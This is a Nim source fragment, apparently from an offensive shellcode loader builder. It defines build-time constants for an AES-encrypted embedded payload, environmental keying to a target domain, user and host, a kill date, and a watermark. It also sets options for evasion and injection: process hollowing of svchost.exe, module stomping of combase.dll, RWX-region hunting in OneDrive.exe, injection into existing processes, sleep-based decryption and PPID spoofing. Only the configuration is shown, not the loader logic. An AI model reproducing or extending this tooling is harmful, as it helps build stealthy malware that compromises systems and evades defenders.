#═══════════════════════════════════════════════════════════════
# EMBEDDED PAYLOAD DATA (Injected by builder)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  # These constants are injected by the builder
  # const EMBEDDED_SHELLCODE = "base64_aes_encrypted_data"
  # const EMBEDDED_KEY = [0x00'u8, ...]  # 32 bytes
  # const EMBEDDED_IV = [0x00'u8, ...]   # 16 bytes
  # const TARGET_DOMAIN = ""
  # const TARGET_USERNAME = ""
  # const TARGET_HOSTNAME = ""
  # const KILL_DATE = ""
  # const EXECUTION_DELAY = 0
  # const WATERMARK = ""

  # Placeholder - will be replaced by builder
  const EMBEDDED_SHELLCODE {.strdefine.} = ""
  const EMBEDDED_KEY_STR {.strdefine.} = ""
  const EMBEDDED_IV_STR {.strdefine.} = ""
  const TARGET_DOMAIN {.strdefine.} = ""
  const TARGET_USERNAME {.strdefine.} = ""
  const TARGET_HOSTNAME {.strdefine.} = ""
  const KILL_DATE {.strdefine.} = ""
  const EXECUTION_DELAY {.intdefine.} = 0
  const WATERMARK {.strdefine.} = "PURPLESHADE"
  const CARO_SLEEP_MS {.intdefine.} = 10000  # Caro-Kann decryptor sleep time
  const CALLBACK_CHAIN_DELAY {.intdefine.} = 0  # Total delay across all callbacks in ms (divided by 14)
  const SPAWN_PROCESS_PATH {.strdefine.} = ""   # Spawn new process and inject (full path)
  const INJECT_PROCESS_NAME {.strdefine.} = ""  # Inject into existing process (name only)
  const HOLLOW_TARGET_PATH {.strdefine.} = ""   # Process hollowing target (default: svchost.exe)
  const MODULE_STOMP_DLL {.strdefine.} = ""     # Module stomping DLL (default: C:\Windows\System32\combase.dll)
  const RWX_TARGET_PROCESS {.strdefine.} = "OneDrive.exe"  # RWX hunting target (default: OneDrive.exe)
  const PPID_PARENT_NAME {.strdefine.} = ""  # Parent process name for PPID spoofing (empty = disabled)

